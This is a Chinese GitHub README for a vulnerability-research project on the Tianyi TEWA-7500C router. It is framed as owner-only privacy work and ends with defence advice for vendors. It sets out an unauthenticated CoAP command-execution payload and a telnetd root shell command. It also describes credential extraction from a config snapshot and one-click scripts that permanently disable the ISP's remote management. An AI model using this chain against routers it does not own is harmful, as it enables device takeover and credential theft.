# TEWA-7500C CoAP 未认证 RCE 与隐私控制研究

> 天邑 TEWA-7500C（中国移动定制，海思 Hi5682 / HGS 平台）的授权安全测试记录：
> 从一个未认证的 AndLink CoAP 命令执行漏洞出发，拿到设备 shell，提取全部凭据，
> 并**持久化关闭运营商远程管理（TR-069/ITMS）**——不杀进程，只改它的配置。

**方法学参考**：[Viper-Boss/zte-f7610m0-coap-rce-research](https://github.com/Viper-Boss/zte-f7610m0-coap-rce-research)
（ZTE F7610M0 同类 CoAP RCE 与隐私整改研究，本文将其思路移植到天邑 HGS 平台并补齐该平台特有细节。）

## ⚠️ 免责声明

- 本项目所有实验仅在**研究者本人自有设备**上进行，目的是保护自己的隐私（关闭对自己设备的远程监控）
- 仅用于自有设备授权测试、安全研究与固件分析教学
- 仓库不含任何真实设备凭据/账号/SN/MAC（已全部脱敏）
- 严禁用于任何未授权设备

## 核心发现（4 项）

1. **未认证 RCE**：UDP 5683 AndLink CoAP 服务，`POST /qlink/wlantest` + `{"LinuxOrder": "<shell>"}` 即任意命令执行（uid=1001、gid=CMCCAdmin、groups 含 root），无任何认证，与 ZTE F7610M0 的漏洞同源
2. **明文凭据快照**：`/config/work/lastgood.xml`（gzip+tar）内含**全部**凭据明文——超级管理员密码（动态轮换）、宽带 PPPoE、WiFi、ACS、telnet/ssh
3. **Web 层行为陷阱**：限流静默 CL:0、keep-alive 4 秒掐连接、会话 3 请求配额——表现为各种诡异 401/404/空响应，本文给出完整行为模型与绕过方法
4. **持久化整改通道**：`/setHbusData`（msgType 212）写真配置库。**杀 tr69c 是死路**（有监督自愈），写库才是正道：改掉它的 ACS 地址和上报开关，进程活着但数据传不出，重启不回滚

## 利用链

```
CoAP RCE (UDP 5683, 无认证)
   └─> busybox telnetd -l /bin/sh -p 2323   稳定 shell
         └─> 解包 /config/work/lastgood.xml  提取当前超密等全部凭据
               └─> CMCCAdmin Web 登录 (challenge + AES-256-CTR 协议)
                     └─> POST /setHbusData (msgType 212) 写真配置库
                           ├─ ManagementServer.PeriodicInformEnable = 0
                           ├─ ManagementServer.URL = http://127.0.0.1:9/RMS  (黑洞)
                           └─ ServiceManage.TelnetEnable = 1  (官方 root 级开关, 持久)
                                 └─> tr69c 存活但 ACS 连接数 = 0, 监控断供
```

## 固件镜像（Release 下载）

完整固件 dump 已放在 [Releases · firmware-v1](https://github.com/Viper-Boss/tewa-7500c-coap-rce-research/releases/tag/firmware-v1)：

| 文件 | 内容 | 大小 |
|---|---|---|
| `mtd0.bin` | bootloader (u-boot) | 512KB |
| `mtd1/2.bin` | kernel A/B | 1MB ×2 |
| `mtd3/4.bin` | u-boot 环境 | 512KB ×2 |
| `mtd5/6.bin` | rootfs A/B (squashfs) | 10MB ×2 |
| `mtd7/8.bin` | data A/B 分区 | 73MB ×2 |
| `mtd9.bin` | 出厂参数区 | 512KB |
| `ubiblock0_0.rootfs.bin` | 主 rootfs (squashfs, 58MB) | 58MB |
| `ubiblock0_1.overlay.bin` | overlay 卷 | 1.3MB |
| `cmcc_app.tar` | OSGi Java 应用全量 jar (cmcc_app) | 20MB |

**隐私处理**：含设备特定数据的分区**不上传**——配置卷（mtd10 内含 WiFi/账号配置，明文）、`/config/work` 配置快照（全量凭据明文）、出厂/日志目录（SN/MAC/宽带信息）。所有上传文件均通过设备标识（SN/MAC/宽带账号/全部密码）二进制级扫描确认零命中。研究者可用 `scripts/ont_privacy_dump.py` 在自有设备上提取这些排除项。

## 一键脚本

```bash
pip install pycryptodome

# 1) 未认证 RCE + 全部凭据导出（含当前动态超密）
python scripts/ont_privacy_dump.py

# 2) 持久化关闭 TR-069 + 开启官方 telnet（自动提取超密）
#    --src-ip 指定本机在 192.168.1.x 网段的源 IP（建议先 netsh 加临时别名绕限流）
python scripts/ont_tr069_off.py --src-ip 192.168.1.95

# 3) 全量固件备份（mtd 分区 + UBI 卷 + 配置 + 应用）
python scripts/backup_receiver.py        # PC 接收端（:8001）
python scripts/ont_backup.py --pc-ip <你的PC局域网IP>
```

底层组件脚本：`ont_login.py`（登录协议）、`ont_coap.py`（CoAP 客户端+RCE）、`ont_telnet.py`（shell 通道）、`ont_shell.py`（命令行辅助）、`http_relay.py`（HTTP 命令中继）。

## 文档

- [漏洞分析与利用链详解](docs/vulnerability-analysis.md) —— 每个漏洞的细节、踩坑清单、IOC、防御建议

## 整改结果（自有设备）

| 配置项 | 整改前 | 整改后 |
|---|---|---|
| `ManagementServer.PeriodicInformEnable` | 1 | **0** |
| `ManagementServer.URL` | 省公司 RMS 服务 | **http://127.0.0.1:9/RMS** |
| `ServiceManage.TelnetEnable` | 0 | **1**（持久化，重启自启） |

三项均通过落盘快照（lastgood.xml 重写）验证持久化，重启不回滚。

## 防御建议（面向厂商/运营商）

1. 生产固件移除 CoAP 调试路径（`/qlink/wlantest`）或强认证
2. 配置快照凭据字段加密存储（当前全明文，权限 666）
3. 超密防爆破不要静默丢包（CL:0 反而成了"密码错误"的侧信道）
4. hbus 配置写通道应校验调用方身份
5. telnet/ssh 调试开关不应由单一配置对象控制且对局域网暴露
